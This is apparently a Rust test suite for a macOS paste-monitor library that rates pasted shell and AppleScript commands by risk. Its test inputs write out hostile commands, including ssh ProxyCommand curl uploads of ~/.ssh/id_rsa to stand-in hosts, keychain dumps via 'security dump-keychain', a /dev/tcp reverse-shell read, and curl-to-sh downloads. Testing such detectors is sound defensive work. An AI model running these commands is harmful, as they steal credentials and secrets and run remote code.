use std::time::Instant;
use yopo_rs::{LIMIT, check, check_applescript, monitor_classify, selection_is_applescript};

#[test]
fn matches_manual_shell_corpus() {
    for row in include_str!("../../../fixtures/command-check/cases.tsv")
        .lines()
        .filter(|r| !r.starts_with('#'))
    {
        let mut fields = row.splitn(4, '|');
        let reason = fields.nth(2).unwrap();
        let input = fields
            .next()
            .unwrap()
            .replace("\\n", "\n")
            .replace("\\u200b", "\u{200b}");
        let manual = check(&input).render();
        let expected = match (manual.lines().next().unwrap(), reason) {
            ("Suspicious", _) => 1,
            ("High risk", "download-run-insecure" | "download-run-obfuscated") => 3,
            ("High risk", _) => 2,
            ("Inconclusive" | "Not analyzed" | "No warning signs found", _) => 0,
            _ => panic!("unexpected verdict"),
        };
        assert_eq!(monitor_classify(input.as_bytes()), expected, "{reason}");
    }
}

#[test]
fn a_copy_command_selects_the_shell_only_where_no_line_decides() {
    assert_eq!(monitor_classify(b"scp ~/.ssh/id_rsa host.invalid:"), 2);
    assert_eq!(
        monitor_classify(b"rsync -a ~/.aws/ host.invalid:backup/"),
        2
    );
    // A later line that is clearly AppleScript decides, as before.
    assert!(selection_is_applescript(
        "scp notes.txt host.invalid:\ndisplay dialog \"example\""
    ));
}

#[test]
fn an_ssh_command_selects_the_shell_where_no_line_decides() {
    for input in [
        "ssh -o ProxyCommand='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
        "sftp -o 'ProxyCommand curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 2, "{input}");
    }
    // What runs on the other host is not read, so these raise no alert.
    for input in [
        "ssh user@host.invalid 'sudo systemctl restart nginx'",
        "ssh -i ~/.ssh/id_rsa -N -L 8080:localhost:80 user@host.invalid",
        "sftp user@host.invalid",
        // A sentence can start with the name.
        "ssh keys live in ~/.ssh and should never be shared.\nRun security dump-keychain to see them.",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0, "{input}");
    }
    assert!(selection_is_applescript(
        "ssh user@host.invalid\ndisplay dialog \"example\""
    ));
}

#[test]
fn route_once_by_outer_syntax() {
    for (input, expected) in [
        ("do shell script \"echo hello\"", 4),
        (
            "-- sample\nset cmd to \"security dump-keychain\"\ndo shell script cmd",
            5,
        ),
        (
            "display dialog \"example\" default answer \"\" with hidden answer",
            4,
        ),
        ("osascript -e 'do shell script \"echo hello\"'", 1),
        (
            "/usr/bin/osascript -e 'do shell script \"security dump-keychain\"'",
            2,
        ),
        ("curl -k https://get.invalid\nsecurity dump-keychain", 2),
        ("echo $HOME\npbpaste", 1),
    ] {
        let manual = if expected >= 4 {
            check_applescript(input)
        } else {
            check(input)
        };
        assert_eq!(
            manual.code(),
            if matches!(expected, 1 | 4) { 10 } else { 11 }
        );
        assert_eq!(monitor_classify(input.as_bytes()), expected);
    }
}

#[test]
fn prose_that_starts_with_a_sink_name_stays_silent() {
    for input in [
        "source code is on GitHub",
        "node 20 is required",
        "python is installed",
        ". is the current directory",
        "eval the options first",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0, "{input}");
    }
}

#[test]
fn prose_that_starts_with_a_command_name_stays_silent() {
    for input in [
        "crontab is a scheduler",
        "tccutil can reset permissions",
        "nc is a networking tool",
        "netcat is a networking tool",
        "dscl is a directory utility",
        "ioreg shows the registry",
        "system_profiler lists hardware",
        "tee is a pipe fitting",
        "sqlite3 is a database engine",
        "su is short for substitute user",
        "fish is a friendly shell",
        "find the files in ~/.ssh first",
        "find is the tool, and -exec runs a command",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0, "{input}");
    }
}

#[test]
fn prose_that_starts_with_a_wrapper_name_stays_silent() {
    for input in [
        "time is running out",
        "nice work everyone",
        "timeout after 5 seconds",
        "arch is short for architecture",
        "caffeinate keeps the Mac awake",
        "xargs builds command lines",
        "nohup keeps a job running",
        "builtin commands are listed below",
        "noglob turns off filename generation",
        "nocorrect is a zsh word",
        "ionice sets the priority for the disk",
        "chroot changes the root folder",
        "unbuffer turns off buffering",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0, "{input}");
    }
}

#[test]
fn a_wrapper_name_alone_selects_the_shell() {
    // No shell punctuation: only the first word can select an analyzer.
    for (input, expected) in [
        ("timeout 5 security dump-keychain", 2),
        ("time security dump-keychain", 2),
        ("nice -n 5 security dump-keychain", 2),
        ("caffeinate -i security dump-keychain", 2),
        ("arch -x86_64 security dump-keychain", 2),
        ("xargs security dump-keychain", 2),
        ("nohup security dump-keychain", 2),
        ("ionice -c3 security dump-keychain", 2),
        ("chroot / security dump-keychain", 2),
        ("unbuffer security dump-keychain", 2),
        ("noglob security dump-keychain", 2),
        ("nocorrect security dump-keychain", 2),
        ("builtin eval security dump-keychain", 2),
        ("env -S 'security dump-keychain'", 2),
        ("tcsh -c 'security dump-keychain'", 2),
        ("su <<< 'security dump-keychain'", 2),
        ("find . -exec security dump-keychain {} +", 2),
        ("find . -ok security dump-keychain", 2),
        ("find . -name x -print", 0),
        // The line after a backslash and a Windows line ending is read too.
        ("echo hi \\\r\nsecurity dump-keychain", 2),
        ("ls \\\r\n  -la\r\n", 0),
        ("timeout 5 pbpaste", 1),
        ("timeout 5 security dump-keychain\nthen restart", 2),
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), expected, "{input}");
    }
    // A later line that is clearly AppleScript still decides.
    let script = "display dialog \"hi\" default answer \"\" with hidden answer";
    for prose in ["time is running out", "nice work everyone"] {
        let input = format!("{prose}\n{script}");
        assert_eq!(
            monitor_classify(input.as_bytes()),
            monitor_classify(script.as_bytes()),
            "{input}"
        );
        assert!(selection_is_applescript(&input), "{input}");
    }
}

#[test]
fn prose_before_a_shell_script_statement_keeps_the_alert() {
    let input = "source code below\ndo shell script \"echo hello\"";
    assert_eq!(monitor_classify(input.as_bytes()), 4);
}

#[test]
fn prose_before_applescript_does_not_choose_the_shell() {
    for script in [
        "display dialog \"hi\"",
        // Raises an alert, so a wrong choice of analyzer shows in the category.
        "display dialog \"hi\" default answer \"\" with hidden answer",
    ] {
        for prose in [
            "source code below",
            "node 20 is required",
            "python is installed",
            ". is the current directory",
            "eval the options first",
        ] {
            let input = format!("{prose}\n{script}");
            assert_eq!(
                monitor_classify(input.as_bytes()),
                monitor_classify(script.as_bytes()),
                "{input}"
            );
            assert!(selection_is_applescript(&input), "{input}");
        }
    }
}

#[test]
fn a_sink_name_alone_selects_the_shell() {
    // No shell punctuation: only the first word can select an analyzer.
    for (input, expected) in [
        ("dash -c 'security dump-keychain'", 2),
        ("dash -c 'security dump-keychain'\nthen restart", 2),
        ("ksh -c 'pbpaste'", 1),
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), expected, "{input}");
    }
}

#[test]
fn a_decoder_with_silenced_errors_raises_an_alert() {
    let input = "echo cHJpbnQoMSk= | base64 -d 2>/dev/null | python3";
    assert_eq!(monitor_classify(input.as_bytes()), 2);
}

#[test]
fn a_port_check_raises_the_suspicious_alert() {
    assert_eq!(monitor_classify(b"echo > /dev/tcp/localhost/5432"), 1);
}

#[test]
fn socket_input_in_a_substitution_raises_the_high_risk_alert() {
    let input = "bash -c \"$(</dev/tcp/192.0.2.1/4444)\"";
    assert_eq!(monitor_classify(input.as_bytes()), 2);
}

#[test]
fn silent_and_byte_limits() {
    for input in [
        "",
        "\t",
        "Hello\u{200b} world",
        "https://get.invalid",
        "pbpaste\0",
        "echo $HOME",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0);
    }
    assert_eq!(monitor_classify(b"pbpaste\xff"), 0);
    let mut input = "pbpaste #é".to_owned();
    input.push_str(&" ".repeat(LIMIT - input.len()));
    assert_eq!(monitor_classify(input.as_bytes()), 1);
    input.push(' ');
    assert_eq!(monitor_classify(input.as_bytes()), 0);
}

#[test]
fn time_synthetic_classifications() {
    let mut samples = Vec::new();
    for i in 0..100 {
        let mut input = format!("curl http://get.invalid/{i} | sh #");
        input.push_str(&"x".repeat(4096 - input.len()));
        let start = Instant::now();
        assert_eq!(monitor_classify(input.as_bytes()), 3);
        samples.push(start.elapsed());
    }
    samples.sort_unstable();
    eprintln!(
        "100 offline classifications, 4 KiB each, p95 {:?}",
        samples[94]
    );
}
